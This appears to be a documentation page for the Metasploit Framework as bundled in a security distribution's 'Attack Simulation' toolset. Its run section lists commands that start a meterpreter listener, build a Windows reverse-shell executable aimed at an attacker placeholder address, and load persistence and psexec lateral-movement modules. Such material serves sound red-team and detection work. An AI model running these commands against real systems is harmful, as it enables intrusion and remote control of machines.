# Metasploit Framework

<span class="cat-badge" style="background:#D9724C">system</span>

Installed system-wide via Rapid7's own installer, fully baked in.

![Metasploit Framework screenshot](../../assets/screenshots/010-metasploit.png)

## How to run

```bash
# Initial access — start a listener and generate a matching stager
msfconsole -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 0.0.0.0; run"
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=4444 -f exe -o payload.exe

# Persistence (post-exploitation, from an active meterpreter session)
use post/windows/manage/persistence_exe

# Lateral movement (needs valid target creds)
use exploit/windows/smb/psexec
```

!!! note
    version tracks whatever's current in Rapid7's official apt repo at ISO-build time (`config/archives/metasploit.list.chroot`) — check the exact build with `msfconsole -v`.


## Reference

[https://github.com/rapid7/metasploit-framework](https://github.com/rapid7/metasploit-framework)

---

*Part of the **Attack Simulation** toolset in DetectOps.*
